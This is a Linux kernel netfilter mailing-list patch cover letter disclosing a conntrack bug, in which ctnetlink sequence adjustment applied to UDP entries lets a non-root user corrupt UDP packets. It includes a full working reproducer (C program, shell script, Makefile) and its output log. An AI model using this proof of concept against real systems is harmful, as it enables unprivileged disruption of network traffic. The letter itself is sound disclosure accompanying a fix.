Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=209.85.222.170
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1798190687;
	b=DlXMDUpSG4npiKXGHwT2P6GQyIWKOvFrYNcddficRY+rIn2V+XPEfwoYHZ3Mpv62O5ye
	 viSx9MaXZHKS/gAVIAwJ5C+LW52lmWvuoDk2ZkALgc/JeeGdqmdTyNAoTu6GOMt524//1
	 TDeJ1vs+0Dmab1AaLFoxoKNW3XmXpXmdC4Bsn3tXKgMTuq1LnOnmmRabE9h7WLEFIQKGO
	 S4fdNVjRKdpoJdV0zfO9y5OXNOl+KiIUIYq38+9MvF0NG7SzE390CJimnt59A4eJQwo97
	 p5aENYn0IE17fF3CPv8pL/ng6G6/B722C9hN0m1YNSswsJMf1WUUen+kL3KoVaY8/7g==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798190687;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Gm-Message-State:X-Gm-Gg:X-Received:Received:From:To:Cc:Subject:
	 Date:Message-ID:X-Mailer:MIME-Version:Content-Transfer-Encoding;
	bh=g87ypDkNKR56SYPJtsLfRm1s5ocMIqvjYum5z7yyiZA=;
	b=3j2RYEL9Yb3Ue/OxH95o9gWRCWEXQnoTCdwiFEgwI9jjtKrpJBHTAtVzlvNlFlpMyEx2
	 BVq6Ja+GNCvLX9zrjQeB0LQxVnM0ZSXG/eXEQQKuq0TbdBxkBOtoqzrUp7rzcnwGO5Frk
	 xdyJfwB6KYng8Ro1umP7sDt7E4/dXnfWxFuSpJLsi2cX/BNgdXaIf+FB7US0vhgqCM5cu
	 Zd8NKe2Y+8YHDpp1QFX4RxvxgbTpe6nqASuIB9aGalcm40rl55Fz0yQJlbIbh750gWB1E
	 geO8AiVs5sw5nB9sIL5qcWO/NGZfkkLvsWe/jdjuFuYNiHTmKPvTsMnDuC7XNryEzcQ==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=nebusec.ai;
	spf=pass smtp.mailfrom=nebusec.ai;
	dkim=pass header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=Crf22Iov;
	arc=none smtp.remote-ip=209.85.222.170
Received: from mail-qk1-f170.google.com (mail-qk1-f170.google.com [209.85.222.170])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 4B961606A31A
	for <netfilter-devel@vger.kernel.org>; Fri, 25 Dec 2026 09:24:47 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 4B961606A31A
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=quarantine dis=none) header.from=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=Crf22Iov
Received: by mail-qk1-f170.google.com with SMTP id af79cd13be357-952e8420bdbso338622485a.2
        for <netfilter-devel@vger.kernel.org>; Fri, 25 Dec 2026 01:24:47 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=nebusec.ai; s=google; t=1798190686; x=1798795486; darn=vger.kernel.org;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:from:to:cc:subject:date:message-id:reply-to:content-type;
        bh=g87ypDkNKR56SYPJtsLfRm1s5ocMIqvjYum5z7yyiZA=;
        b=Crf22Iov7Iiy0f06L8pTtSaCnBohAUo/rxh/h6Oh+bwUyj7yXZ9Qg3UM4m/9aAaeSs
         37kI/t8YFxP6V/tO9tlWFp+z/pYpw/JXfbVeEZ+5zDG3ZgFyJQ74A0bWnrHujazkDmCE
         orCtRVpEqXVEhbKwdzkBXZalBMhcYJ/UKTrvF4FferK3vlgbi1e4JXOWxGAB+KMCki6J
         DX0gPz4oVthKFIWwvh8XDR2kvdiUQxm1IuItp1VWMQt9H9WR2L1WsYrrGzRNAKfrPtTP
         2HjFAc0Ct+ndAlEc5TKRfd16fzkdVPx1GOFPXYXi14EallVZ2ZvPlrhEdh5/dXGmqq03
         5nFA==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798190686; x=1798795486;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:x-gm-gg:x-gm-message-state:from:to:cc:subject:date
         :message-id:reply-to:content-type;
        bh=g87ypDkNKR56SYPJtsLfRm1s5ocMIqvjYum5z7yyiZA=;
        b=ZxS9YLrz2rhmttPhwho8iGE+YFJTX1ei0g4U3CQJkoxPIJBDVDqQ9pKEj73LGZAENI
         95C5yzWmQhu48l+k/zRYGwL1d3w5BS70HydQ9TomaDYO5wAaAuVr/tKV58kzX/jgVLz/
         62sfCmxNEFu2ZVUg++7WhU6Z9LVFEWITN0hs1K47IxN04Nrf+rxLYe5ZyljA0xqdkB9w
         hcGOXSG1Krx5Az36KnxpSUDR5PDHGCqGGujGmj14CQ6uyzGZJZdHPNdgctakhnVt50qe
         KjpxDfXjsgXK8hqoFu4OkWIxUgWbE7MWvL3tWYfzsDJ7lxRKvQri4WXDkGsrjBoH7TK9
         3GkQ==
X-Gm-Message-State: AB4q+uFtejDo4n2m8MXZwQdYHN58RZ4RKOxmrUWlTxIFySmja3xl8VJq
	V2OAeemb5lC3eG3k4BFwuaY3UpasoaaAVfhWaMoobweKwtWzhzKaSzbwW+ZI40s7UL1FAB5DIN0
	sHYEK/U7Bq3s=
X-Gm-Gg: AZFdTZeo0x4V8RCGLGNhsyL2xEM2NzO9DilNduxiXYoG2FVvTi3/EzJybXhZN8HC/VV
	Y1Hi8mYsezzmTf7Np6w3TEvkewckAGd6DXH9oLZLoq3XIbFs1h3I/39GBpF5ki7yUdmJpOt/O83
	R8yrAOTrYRheu/nNavEeV2qh3YN5xruMAhzMGpcqE2CLX1hwGLDIbW4kc7UVbh5kFKl9WfILpZ0
	1t4rq4AXzi+GKrqU1bORWbBBjMeXD1IVvFqs4h26s/WxxOTX+H5SNKQKTc+zy/enj6RLLrHv/hT
	sE1VYghmcESf7OuJNVBI3ukhOP2tbFg3WYK6KVP4INkrlzDpi8rVNI8NscMpJusDNchwWTh2NdD
	dhyT2PQPLwLz7YNLHjDxP9A633kgSROkkpa1ZghcKSN2ApaY3dhG8Eks+v3QYOE27Y6IqlubyeF
	m/tkzVQQS0nTsOdvffPQo8m9lWE5BxbDKknBueI5+t1kFXqL2SjbMIteyOl0B6MjlC9pSxoqvq1
	xajnpdmgir3itrFxAYhDl024zoP6FFRHWXplLSjwFgtYTyaeArY2kI4g8fmJvH679VkeV3qPmct
	O5dWJkiMbqFjEyIzaFi2V65j/7iAkM+3T6DsPcaFF4vwhaVb1aLagUIu0fs=
X-Received: by 2002:a05:620a:44d5:b0:947:7857:bb7c with SMTP id af79cd13be357-9562c5d1a3bmr2050254885a.33.1798190686103;
        Fri, 25 Dec 2026 01:24:46 -0800 (PST)
Received: from enjou-Legion-Y7000P-2019 ([202.8.105.119])
        by smtp.gmail.com with ESMTPSA id af79cd13be357-95323cac1a0sm1324881085a.37.2026.12.25.01.24.40
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Fri, 25 Dec 2026 01:24:45 -0800 (PST)
From: Ren Wei <weir@nebusec.ai>
To: netfilter-devel@vger.kernel.org
Cc: pablo@netfilter.org,
	fw@strlen.de,
	phil@nwl.cc,
	kaber@trash.net,
	davem@davemloft.net,
	vega@nebusec.ai,
	zzyy19904204639@163.com,
	weir@nebusec.ai
Subject: [PATCH nf 0/1] netfilter: conntrack: reject sequence adjustment for non-TCP
Date: Fri, 25 Dec 2026 17:24:36 +0800
Message-ID: <cover.1798024634.git.zzyy19904204639@163.com>
X-Mailer: git-send-email 2.53.0
X-Mailing-List: netfilter-devel@vger.kernel.org
List-Id: <netfilter-devel.vger.kernel.org>
List-Post: <mailto:netfilter-devel@vger.kernel.org>
List-Help: <mailto:netfilter-devel+help@vger.kernel.org>
List-Subscribe: <mailto:netfilter-devel+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:netfilter-devel+unsubscribe@vger.kernel.org>
List-Owner: <mailto:netfilter-devel+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Transfer-Encoding: 8bit

From: Darong Lu <zzyy19904204639@163.com>

Hi Linux kernel maintainers,

We found an issue in net/netfilter/nf_conntrack_seqadj.c. A non-root user can
trigger it inside user and network namespaces.

The issue is tracked at: https://bugtracker.nebusec.ai/f/12481

Details and a reproducer follow.

---- details below ----

Bug details:

nf_ct_seq_adjust() updates TCP sequence and acknowledgement numbers, but it
does not verify that the conntrack protocol is TCP before treating the
transport header as a struct tcphdr. The ctnetlink interface accepts
CTA_SEQ_ADJ_ORIG and CTA_SEQ_ADJ_REPLY for any L4 protocol, and entries created
through it always receive the seqadj extension. A UDP conntrack can therefore
be marked for sequence adjustment.

When nf_confirm() handles a matching non-loopback packet, it calls
nf_ct_seq_adjust() without checking the conntrack protocol. The UDP header is
then handled as a TCP header. In this run, the UDP length field changed and
tcpdump reported "UDP, bad length 13 > 12". Short packets can also be
dropped when the writable TCP header check fails.

The change rejects sequence adjustment attributes for non-TCP conntracks
and checks the packet protocol before the shared adjustment routine accesses
it as a TCP header. This also skips an ICMP skb attached to a TCP conntrack.

The public helper hardening series adds protocol, tuple, and header checks
around helper dispatch. Those checks still leave sequence adjustment enabled
for a conntrack carrying IPS_SEQ_ADJUST, including the NFQUEUE reinjection
path that calls nf_ct_seq_adjust() from nf_confirm_cthelper(). The protocol
check in the shared adjustment routine closes that remaining path.

Affected upstream versions:

The unrestricted ctnetlink sequence-adjustment setter was introduced by
13eae15a244b in v2.6.25-rc1. Upstream kernels based on v2.6.25 through
v7.4-rc7 are affected when the required
configuration and runtime conditions below are present. The supplied patch
fixes the current pre-fix tree and is suitable for stable backport review.

Runtime requirements:

The guest kernel needs the following options:

    CONFIG_NF_CONNTRACK=y
    CONFIG_NF_CT_NETLINK=y
    CONFIG_NETFILTER_NETLINK=y
    CONFIG_NETFILTER_XTABLES=y
    CONFIG_NETFILTER_XT_MATCH_CONNTRACK=y
    CONFIG_IP_NF_IPTABLES=y
    CONFIG_IP_NF_FILTER=y
    CONFIG_IP_NF_RAW=y
    CONFIG_NET_NS=y
    CONFIG_USER_NS=y
    CONFIG_DUMMY=y

CONFIG_KASAN=y was enabled in the validation guest, but is not required for
the packet corruption result. No additional sysctl setting is required.
The guest also needs gcc, make, iproute2, iptables-legacy, tcpdump, and
timeout.

The user must enter a new user and network namespace with
`unshare -Urn`. This gives CAP_NET_ADMIN in the new network namespace, which
NFNETLINK requires to install the conntrack state. The conntrack hooks must
be enabled before sending the packet; poc.sh does this with an iptables
conntrack match and uses a writable XTABLES_LOCKFILE. A non-loopback dummy
interface and a route to the destination are required. tcpdump is started
before the packet is sent, and the UDP tuple must match the tuple installed
by the PoC.

Reproducer:

    mkdir -p ~/seqadj-poc
    cp Makefile poc.c poc.sh ~/seqadj-poc/
    cd ~/seqadj-poc
    make
    gcc -O2 -static -o poc poc.c
    unshare -Urn sh -lc 'cd ~/seqadj-poc && sh ./poc.sh'

poc.sh invokes the PoC with the three concrete arguments used in the run:

    ./poc dummy0 10.23.0.1 198.51.100.1

The direct command is run after the interface, route, conntrack hook, and
capture setup performed by poc.sh. We run the PoC in a 2 vCPU, 2 GB RAM x86
QEMU environment.

------BEGIN Makefile------

CC ?= cc
CFLAGS ?= -O2 -Wall -Wextra

all: poc

poc: poc.c
	$(CC) $(CFLAGS) -o $@ $<

clean:
	rm -f poc

.PHONY: all clean

------END Makefile--------

------BEGIN poc.sh------

#!/bin/sh
set -eu

PATH=/usr/sbin:/usr/bin:/sbin:/bin:$PATH

DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
IFACE=${IFACE:-dummy0}
SRC_IP=${SRC_IP:-10.23.0.1}
DST_IP=${DST_IP:-198.51.100.1}
DST_NET=${DST_NET:-198.51.100.0/24}
IPTABLES=${IPTABLES:-iptables-legacy}
TCPDUMP_LOG=${TMPDIR:-/tmp}/nf-ct-seqadj-tcpdump.$$
XTABLES_LOCKFILE=${XTABLES_LOCKFILE:-${TMPDIR:-/tmp}/xtables.lock}

export XTABLES_LOCKFILE

cleanup() {
	"$IPTABLES" -D OUTPUT -m conntrack --ctstate NEW,ESTABLISHED -j ACCEPT 2>/dev/null || true
	ip link del "$IFACE" 2>/dev/null || true
	rm -f "$TCPDUMP_LOG"
}

if [ "$(id -u)" -ne 0 ]; then
	echo "run as root or inside unshare -Urn" >&2
	exit 1
fi

command -v ip >/dev/null 2>&1 || {
	echo "iproute2 is required" >&2
	exit 1
}
command -v "$IPTABLES" >/dev/null 2>&1 || {
	echo "$IPTABLES is required" >&2
	exit 1
}
command -v tcpdump >/dev/null 2>&1 || {
	echo "tcpdump is required" >&2
	exit 1
}

trap cleanup EXIT INT TERM

if [ ! -x "$DIR/poc" ]; then
	make -C "$DIR"
fi

"$IPTABLES" -D OUTPUT -m conntrack --ctstate NEW,ESTABLISHED -j ACCEPT 2>/dev/null || true
"$IPTABLES" -I OUTPUT 1 -m conntrack --ctstate NEW,ESTABLISHED -j ACCEPT

ip link set lo up
ip link del "$IFACE" 2>/dev/null || true
ip link add "$IFACE" type dummy
ip addr add "$SRC_IP/24" dev "$IFACE"
ip link set "$IFACE" up
ip route replace "$DST_NET" dev "$IFACE" src "$SRC_IP"

timeout 8 tcpdump -Z root -nn -vvv -XX -i "$IFACE" -c 1 \
	"udp and src host $SRC_IP and dst host $DST_IP" >"$TCPDUMP_LOG" 2>&1 &
TCPDUMP_PID=$!
sleep 1

"$DIR/poc" "$IFACE" "$SRC_IP" "$DST_IP" || true
wait "$TCPDUMP_PID" || true

cat "$TCPDUMP_LOG"

if grep -q "UDP, bad length 13 > 12" "$TCPDUMP_LOG"; then
	echo "[+] observed UDP length corruption after conntrack seqadj"
	exit 0
fi

echo "[!] did not observe the expected corrupted UDP length" >&2
exit 1

------END poc.sh--------

------BEGIN poc.c------

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <linux/netfilter/nfnetlink.h>
#include <linux/netfilter/nfnetlink_conntrack.h>
#include <linux/netlink.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define CT_TIMEOUT_SECS 300
#define SEQADJ_DELTA 0x00010000U
#define MAX_NLMSG 4096

#define ATTR_OK(attr, len) \
	((len) >= (int)sizeof(struct nlattr) && \
	 (attr)->nla_len >= sizeof(struct nlattr) && \
	 (attr)->nla_len <= (len))
#define ATTR_NEXT(attr, len) \
	((len) -= NLA_ALIGN((attr)->nla_len), \
	 (struct nlattr *)((char *)(attr) + NLA_ALIGN((attr)->nla_len)))

static void die(const char *what)
{
	perror(what);
	exit(EXIT_FAILURE);
}

static void die_msg(const char *what)
{
	fprintf(stderr, "%s\n", what);
	exit(EXIT_FAILURE);
}

static struct nlattr *nlmsg_tail(struct nlmsghdr *nlh)
{
	return (struct nlattr *)((char *)nlh + NLMSG_ALIGN(nlh->nlmsg_len));
}

static void addattr_l(struct nlmsghdr *nlh, size_t maxlen, int type,
		      const void *data, size_t alen)
{
	size_t len = NLA_ALIGN(NLA_HDRLEN + alen);
	struct nlattr *nla;

	if (NLMSG_ALIGN(nlh->nlmsg_len) + len > maxlen)
		die_msg("netlink attribute buffer overflow");

	nla = nlmsg_tail(nlh);
	nla->nla_type = type;
	nla->nla_len = NLA_HDRLEN + alen;
	if (alen)
		memcpy((char *)nla + NLA_HDRLEN, data, alen);
	memset((char *)nla + nla->nla_len, 0, len - nla->nla_len);
	nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + len;
}

static struct nlattr *addattr_nest_start(struct nlmsghdr *nlh, size_t maxlen,
					 int type)
{
	struct nlattr *nest = nlmsg_tail(nlh);

	addattr_l(nlh, maxlen, type, NULL, 0);
	return nest;
}

static void addattr_nest_end(struct nlmsghdr *nlh, struct nlattr *nest)
{
	nest->nla_len = (char *)nlmsg_tail(nlh) - (char *)nest;
}

static void addattr_u8(struct nlmsghdr *nlh, size_t maxlen, int type, uint8_t value)
{
	addattr_l(nlh, maxlen, type, &value, sizeof(value));
}

static void addattr_be16(struct nlmsghdr *nlh, size_t maxlen, int type, uint16_t value)
{
	uint16_t tmp = htons(value);

	addattr_l(nlh, maxlen, type, &tmp, sizeof(tmp));
}

static void addattr_be32(struct nlmsghdr *nlh, size_t maxlen, int type, uint32_t value)
{
	uint32_t tmp = htonl(value);

	addattr_l(nlh, maxlen, type, &tmp, sizeof(tmp));
}

static void build_tuple_v4(struct nlmsghdr *nlh, size_t maxlen, int attrtype,
			   struct in_addr src, struct in_addr dst,
			   uint16_t sport, uint16_t dport)
{
	struct nlattr *tuple, *ip, *proto;

	tuple = addattr_nest_start(nlh, maxlen, attrtype);
	ip = addattr_nest_start(nlh, maxlen, CTA_TUPLE_IP);
	addattr_l(nlh, maxlen, CTA_IP_V4_SRC, &src.s_addr, sizeof(src.s_addr));
	addattr_l(nlh, maxlen, CTA_IP_V4_DST, &dst.s_addr, sizeof(dst.s_addr));
	addattr_nest_end(nlh, ip);

	proto = addattr_nest_start(nlh, maxlen, CTA_TUPLE_PROTO);
	addattr_u8(nlh, maxlen, CTA_PROTO_NUM, IPPROTO_UDP);
	addattr_be16(nlh, maxlen, CTA_PROTO_SRC_PORT, sport);
	addattr_be16(nlh, maxlen, CTA_PROTO_DST_PORT, dport);
	addattr_nest_end(nlh, proto);
	addattr_nest_end(nlh, tuple);
}

static void build_seqadj(struct nlmsghdr *nlh, size_t maxlen, int attrtype)
{
	struct nlattr *nest = addattr_nest_start(nlh, maxlen, attrtype);

	addattr_be32(nlh, maxlen, CTA_SEQADJ_CORRECTION_POS, 0);
	addattr_be32(nlh, maxlen, CTA_SEQADJ_OFFSET_BEFORE, SEQADJ_DELTA);
	addattr_be32(nlh, maxlen, CTA_SEQADJ_OFFSET_AFTER, SEQADJ_DELTA);
	addattr_nest_end(nlh, nest);
}

static void wait_for_ack(int fd, uint32_t seq)
{
	unsigned char buf[8192];
	ssize_t len;

	len = recv(fd, buf, sizeof(buf), 0);
	if (len < 0)
		die("recv(netlink)");

	for (struct nlmsghdr *nlh = (struct nlmsghdr *)buf;
	     NLMSG_OK(nlh, len);
	     nlh = NLMSG_NEXT(nlh, len)) {
		if (nlh->nlmsg_seq != seq)
			continue;

		if (nlh->nlmsg_type == NLMSG_ERROR) {
			struct nlmsgerr *err = (struct nlmsgerr *)NLMSG_DATA(nlh);

			if (err->error) {
				errno = -err->error;
				die("netlink ack");
			}
			return;
		}
	}

	die_msg("missing netlink ack");
}

static bool query_conntrack_seqadj(struct in_addr src, struct in_addr dst,
				   uint16_t sport, uint16_t dport,
				   uint32_t *status_out)
{
	struct {
		struct nlmsghdr nlh;
		struct nfgenmsg nfg;
		unsigned char buf[MAX_NLMSG];
	} req;
	struct sockaddr_nl sa = {
		.nl_family = AF_NETLINK,
	};
	struct iovec iov;
	struct msghdr msg;
	uint32_t seq = ((uint32_t)time(NULL) ^ (uint32_t)getpid()) + 1;
	bool has_seqadj = false;
	int fd;

	fd = socket(AF_NETLINK, SOCK_DGRAM, NETLINK_NETFILTER);
	if (fd < 0)
		die("socket(AF_NETLINK)");

	if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0)
		die("bind(AF_NETLINK)");

	memset(&req, 0, sizeof(req));
	req.nlh.nlmsg_len = NLMSG_LENGTH(sizeof(req.nfg));
	req.nlh.nlmsg_type = (NFNL_SUBSYS_CTNETLINK << 8) | IPCTNL_MSG_CT_GET;
	req.nlh.nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
	req.nlh.nlmsg_seq = seq;
	req.nfg.nfgen_family = AF_INET;
	req.nfg.version = NFNETLINK_V0;
	req.nfg.res_id = htons(0);

	build_tuple_v4(&req.nlh, sizeof(req), CTA_TUPLE_ORIG, src, dst, sport, dport);

	iov.iov_base = &req;
	iov.iov_len = req.nlh.nlmsg_len;
	memset(&msg, 0, sizeof(msg));
	msg.msg_name = &sa;
	msg.msg_namelen = sizeof(sa);
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;

	if (sendmsg(fd, &msg, 0) < 0)
		die("sendmsg(CT_GET)");

	for (;;) {
		unsigned char resp[8192];
		ssize_t len;

		len = recv(fd, resp, sizeof(resp), 0);
		if (len < 0)
			die("recv(CT_GET)");

		for (struct nlmsghdr *nlh = (struct nlmsghdr *)resp;
		     NLMSG_OK(nlh, len);
		     nlh = NLMSG_NEXT(nlh, len)) {
			if (nlh->nlmsg_seq != seq)
				continue;

			if (nlh->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *err = (struct nlmsgerr *)NLMSG_DATA(nlh);

				if (err->error) {
					errno = -err->error;
					die("netlink CT_GET");
				}
				close(fd);
				return has_seqadj;
			}

			if (nlh->nlmsg_type ==
			    ((NFNL_SUBSYS_CTNETLINK << 8) | IPCTNL_MSG_CT_NEW)) {
				struct nlattr *nla;
				int rem = nlh->nlmsg_len - NLMSG_LENGTH(sizeof(struct nfgenmsg));

				for (nla = (struct nlattr *)((char *)NLMSG_DATA(nlh) +
							     NLMSG_ALIGN(sizeof(struct nfgenmsg)));
				     ATTR_OK(nla, rem);
				     nla = ATTR_NEXT(nla, rem)) {
					if ((nla->nla_type & NLA_TYPE_MASK) == CTA_STATUS &&
					    status_out &&
					    nla->nla_len >= NLA_HDRLEN + sizeof(uint32_t)) {
						uint32_t tmp;

						memcpy(&tmp, (char *)nla + NLA_HDRLEN, sizeof(tmp));
						*status_out = ntohl(tmp);
					}
					if ((nla->nla_type & NLA_TYPE_MASK) == CTA_SEQ_ADJ_ORIG)
						has_seqadj = true;
				}
			}
		}
	}
}

static void create_conntrack_with_seqadj(struct in_addr src, struct in_addr dst,
					 uint16_t sport, uint16_t dport)
{
	struct {
		struct nlmsghdr nlh;
		struct nfgenmsg nfg;
		unsigned char buf[MAX_NLMSG];
	} req;
	struct sockaddr_nl sa = {
		.nl_family = AF_NETLINK,
	};
	struct iovec iov;
	struct msghdr msg;
	uint32_t seq = (uint32_t)time(NULL) ^ (uint32_t)getpid();
	int fd;

	fd = socket(AF_NETLINK, SOCK_DGRAM, NETLINK_NETFILTER);
	if (fd < 0)
		die("socket(AF_NETLINK)");

	if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0)
		die("bind(AF_NETLINK)");

	memset(&req, 0, sizeof(req));
	req.nlh.nlmsg_len = NLMSG_LENGTH(sizeof(req.nfg));
	req.nlh.nlmsg_type = (NFNL_SUBSYS_CTNETLINK << 8) | IPCTNL_MSG_CT_NEW;
	req.nlh.nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK | NLM_F_CREATE | NLM_F_EXCL;
	req.nlh.nlmsg_seq = seq;
	req.nfg.nfgen_family = AF_INET;
	req.nfg.version = NFNETLINK_V0;
	req.nfg.res_id = htons(0);

	build_tuple_v4(&req.nlh, sizeof(req), CTA_TUPLE_ORIG, src, dst, sport, dport);
	build_tuple_v4(&req.nlh, sizeof(req), CTA_TUPLE_REPLY, dst, src, dport, sport);
	addattr_be32(&req.nlh, sizeof(req), CTA_TIMEOUT, CT_TIMEOUT_SECS);
	build_seqadj(&req.nlh, sizeof(req), CTA_SEQ_ADJ_ORIG);

	iov.iov_base = &req;
	iov.iov_len = req.nlh.nlmsg_len;
	memset(&msg, 0, sizeof(msg));
	msg.msg_name = &sa;
	msg.msg_namelen = sizeof(sa);
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;

	if (sendmsg(fd, &msg, 0) < 0)
		die("sendmsg(netlink)");

	wait_for_ack(fd, seq);
	close(fd);
}

static void send_udp_probe(const char *ifname, struct in_addr src, struct in_addr dst,
			   uint16_t sport, uint16_t dport)
{
	static const unsigned char payload[12] = {
		0x11, 0x22, 0x33, 0x44,
		0x00, 0x00, 0x66, 0x77,
		0xaa, 0xbb, 0xcc, 0xdd,
	};
	struct sockaddr_in src_addr = {
		.sin_family = AF_INET,
		.sin_port = htons(sport),
		.sin_addr = src,
	};
	struct sockaddr_in dst_addr = {
		.sin_family = AF_INET,
		.sin_port = htons(dport),
		.sin_addr = dst,
	};
	int fd;

	fd = socket(AF_INET, SOCK_DGRAM, 0);
	if (fd < 0)
		die("socket(AF_INET)");

	if (setsockopt(fd, SOL_SOCKET, SO_BINDTODEVICE, ifname, strlen(ifname) + 1) < 0)
		die("setsockopt(SO_BINDTODEVICE)");

	if (bind(fd, (struct sockaddr *)&src_addr, sizeof(src_addr)) < 0)
		die("bind(UDP)");

	if (sendto(fd, payload, sizeof(payload), 0,
		   (struct sockaddr *)&dst_addr, sizeof(dst_addr)) < 0)
		die("sendto(UDP)");

	close(fd);
}

int main(int argc, char **argv)
{
	struct in_addr src;
	struct in_addr dst;
	uint32_t status = 0;
	uint16_t sport;
	uint16_t dport;

	if (argc != 4) {
		fprintf(stderr, "usage: %s <iface> <src-ip> <dst-ip>\n", argv[0]);
		return EXIT_FAILURE;
	}

	if (inet_aton(argv[2], &src) != 1)
		die_msg("invalid source IPv4 address");
	if (inet_aton(argv[3], &dst) != 1)
		die_msg("invalid destination IPv4 address");

	sport = 40000 + (uint16_t)(getpid() % 1000);
	dport = sport + 1;

	printf("[*] interface: %s\n", argv[1]);
	printf("[*] tuple: %s:%u -> %s:%u\n", argv[2], sport, argv[3], dport);
	printf("[*] seqadj delta: 0x%08x\n", SEQADJ_DELTA);

	create_conntrack_with_seqadj(src, dst, sport, dport);
	puts("[*] conntrack entry with CTA_SEQ_ADJ_ORIG installed");
	printf("[*] conntrack dump exposes seqadj: %s, status=0x%08x\n",
	       query_conntrack_seqadj(src, dst, sport, dport, &status) ? "yes" : "no",
	       status);

	send_udp_probe(argv[1], src, dst, sport, dport);
	puts("[*] sent 12-byte UDP payload");
	return EXIT_SUCCESS;
}

------END poc.c--------

----BEGIN crash log----

make: Nothing to be done for 'all'.
[*] interface: dummy0
[*] tuple: 10.23.0.1:40253 -> 198.51.100.1:40254
[*] seqadj delta: 0x00010000
[*] conntrack entry with CTA_SEQ_ADJ_ORIG installed
[*] conntrack dump exposes seqadj: yes, status=0x00000000
[*] sent 12-byte UDP payload
tcpdump: listening on dummy0, link-type EN10MB (Ethernet), snapshot length 262144 bytes
07:32:47.347761 IP (tos 0x0, ttl 64, id 11466, offset 0, flags [DF], proto UDP (17), length 40)
    10.23.0.1.40253 > 198.51.100.1.40254: [bad udp cksum 0x3472 -> 0x6e85!] UDP, bad length 13 > 12
	0x0000:  4e43 9e26 1431 4e43 9e26 1431 0800 4500  NC.&.1NC.&.1..E.
	0x0010:  0028 2cca 4000 4011 d9ae 0a17 0001 c633  .(,.@.@........3
	0x0020:  6401 9d3d 9d3e 0015 3472 1122 3344 0000  d..=.>..4r."3D..
	0x0030:  6677 aabb ccdd                           fw....
1 packet captured
1 packet received by filter
0 packets dropped by kernel
[+] observed UDP length corruption after conntrack seqadj

-----END crash log-----

Best regards,
Darong Lu

Darong Lu (1):
  netfilter: conntrack: reject sequence adjustment for non-TCP

 net/netfilter/nf_conntrack_netlink.c |  6 +++++-
 net/netfilter/nf_conntrack_seqadj.c  | 14 +++++++++++---
 2 files changed, 16 insertions(+), 4 deletions(-)

--
2.53.0
